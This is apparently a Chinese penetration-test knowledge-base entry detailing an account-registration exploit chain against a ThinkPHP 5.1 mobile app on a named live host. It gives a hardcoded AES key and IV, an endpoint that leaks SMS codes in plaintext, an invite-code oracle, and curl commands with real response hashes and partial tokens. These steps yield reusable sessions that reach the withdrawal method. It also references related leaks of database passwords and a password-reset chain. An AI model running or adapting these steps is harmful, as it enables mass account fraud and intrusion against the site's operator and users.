# ThinkPHP /actForPhone 注册链：邀请码硬门被真实推广码打通 → 注册成单 + 可用会话

## 端点与方法（H5 会员端，ThinkPHP 5.1）

| 方法 | 路径 | 作用 |
|---|---|---|
| POST | `/actForPhone/sendPC` | 发短信，**响应体 code 字段明文回吐 4 位码** |
| POST | `/actForPhone/regForPhone` | 注册，需 `recommend`（邀请码） |
| POST | `/actForPhone/login` | 登录，返回新 token + 完整账号档案 |
| POST | `/actForPhone/mybanklist` | 会话自证（token 门） |
| POST | `/actForPhone/tixianForPhone` | 提现方法（身份/金额/绑卡门） |
| GET/POST | `/actForPhone/proxyIndex` | 零 token 可读的推广信息面（候选码来源） |

`name` / `password` 为 **AES-128-CBC(Pkcs7, base64)**：
key `l0FwmUSU7iDMNhdL`、IV `IOWGygDLuKWmEn7U`（H5 JS 硬编码，换构建即失效）。

## 前置

- 零账号；一个未被注册的手机号（自建测试号）。
- `curl -sk --noproxy '*' --resolve <host>:<port>:<回源IP>`，带 SNI + iPhone/H5 UA，串行 ≥3s。
  **裸 IP 无 SNI 会 TLSV1_ALERT_INTERNAL_ERROR**，是最常见的假阴性。

## ① 邀请码三档 oracle（同批条件只换 recommend）

前置：每个号先 `sendPC{name=明文号, action=1, soft_alias=qzc, version=36, channel=h5, source=web}`
取响应体里的 4 位码（实测 4 发全部命中：1249 / 7716 / 9975 / 6205）。

| recommend | 响应 | 含义 |
|---|---|---|
| `817170` | 200 / 88B / md5 ce29556c… `{"status":"_0001","message":"对不起，此邀请码已被禁用，请联系管理员"}` | 在表但状态位关闭 |
| `769707` | 200 / 88B / **逐字节同 md5** | 同上 |
| `994686` | 200 / **314B** / md5 d2042504… `{"status":"_0000","message":"注册成功",...,"token":"4b97b0e6…"}` | **启用，放行注册** |

判档只认 md5 + 文案（不同宿主 body 可能差 1 字节换行，勿跨批比长度）：
- 55B「邀请码不正确」= 该码不在表
- 88B/50B「此邀请码已被禁用」= 在表但关闭
- **314B「注册成功」+ token = 可用码**

候选码的服务端权威来源：零 token 可读的 `proxyIndex` 类接口回包，或已登录用户「我的推广」页 URL 的 `?proxy=` 参数。

## ② 会话自证（token 真实可用）

```bash
curl -sk --noproxy '*' $R "$B/actForPhone/mybanklist" -d "token=<token>&version=36&channel=h5&source=web"
# → 200 / 191B / md5 6053bfa3a1d03e3829a06940e3358726
# {"status":"_0000","message":"返回正确","data":[],"ailarr":[],"pay_data":{...}}
```

对照：无 token → 63B「请求非法,没有用户信息!」；坏 token → 60B「登录失效,请重新登录!」。

```bash
curl -sk --noproxy '*' $R "$B/actForPhone/login" \
  -d "name=<AES(号)>&password=<AES(口令)>&version=36&channel=h5&source=web"
# → 200 / 1123B / uid=<n> / token=<第二个 token> / tixian_balance / min_share_money / LiveDomain ...
```

用 login 返回的 token 再打 `mybanklist` 得到**同一 md5 6053bfa3** ⇒ 两个 token 等价，账号可反复登录、会话可持久复用。

> 附带纠正一个常见误判：新注册号 login 正常，说明「login 查询面整体失效」的结论不成立
> —— 旧号池失效是数据行被清理，不是逻辑坏了。

## ③ 双宿主复现（同一码、同后端）

- `md5892.com:8072` sendPC → 83B「发送成功」code=6205
- `md5892.com:8072` regForPhone{recommend=994686, code=6205} → 200 / 314B / md5 687d6063…「注册成功」token=d2c1b3e2…
- 该 token 打 8072 侧 `mybanklist` → 191B / **同 md5 6053bfa3** ⇒ 会话在旁站同样有效。

## ④ 卡点定位（会话确实进入资金方法体）

```bash
curl -sk --noproxy '*' $R "$B/actForPhone/tixianForPhone" \
  -d "token=<token>&money=100&banktype=1&type=1&version=36&channel=h5&source=web"
# → 200 / 55B {"status":"_0001","message":"请先进行实名认证"}
```

与零 token 时的 63B/60B 是两个完全不同的深度 ⇒ 金额门与身份门均已通过，卡点前移到**实名认证**。

## 影响与定级（为什么是 high）

1. 注册链是取会话的唯一硬门；本轮证明该门可被**真实推广码**直接通过，且该码**零凭据可得** ⇒ 「任意人自助开户」成立。
2. 短信因子结构性失效：注册所需 4 位码由 `sendPC` 明文回吐，注册无需持有手机。
3. 会话可持久复用（注册 token 与 login token 双通）⇒ 可低成本、可重复地生产并保有一批合法账号。
4. 会话已推进到资金方法体内（实名门），是注册链能否支撑后续提现验证的决定性突破。

## 如实边界

- 注册所得账号余额为 0（`lsbalance=0` / `tixian_balance=0`），`mybanklist` 的 `data=[]` 即未绑卡。
- 提现成单仍受「实名认证 + 绑卡 + 余额为 0」三层阻挡；本轮**未成单、未提现、未充值**。
- 未尝试实名认证（需真实身份证+姓名，属写操作且涉及真实身份信息，超出「只用自建账号」边界）。
- 未访问 login 响应体中新出现的 `LiveDomain`（不在授权范围内），仅作记录。

## 相关条目

- ThinkPHP5.1 app_debug 数组参数 500 调试页：`kb#526`
- `forgetPwd` code[] 数组型用户枚举：`kb#27326`
- `regForPhone` recommend 触发 MySQL 1267 回吐 SQL 与库口令：`kb#27348`
- `sendPC` 明文回吐短信码 + forgetPwd 重置口令链：`kb#1345`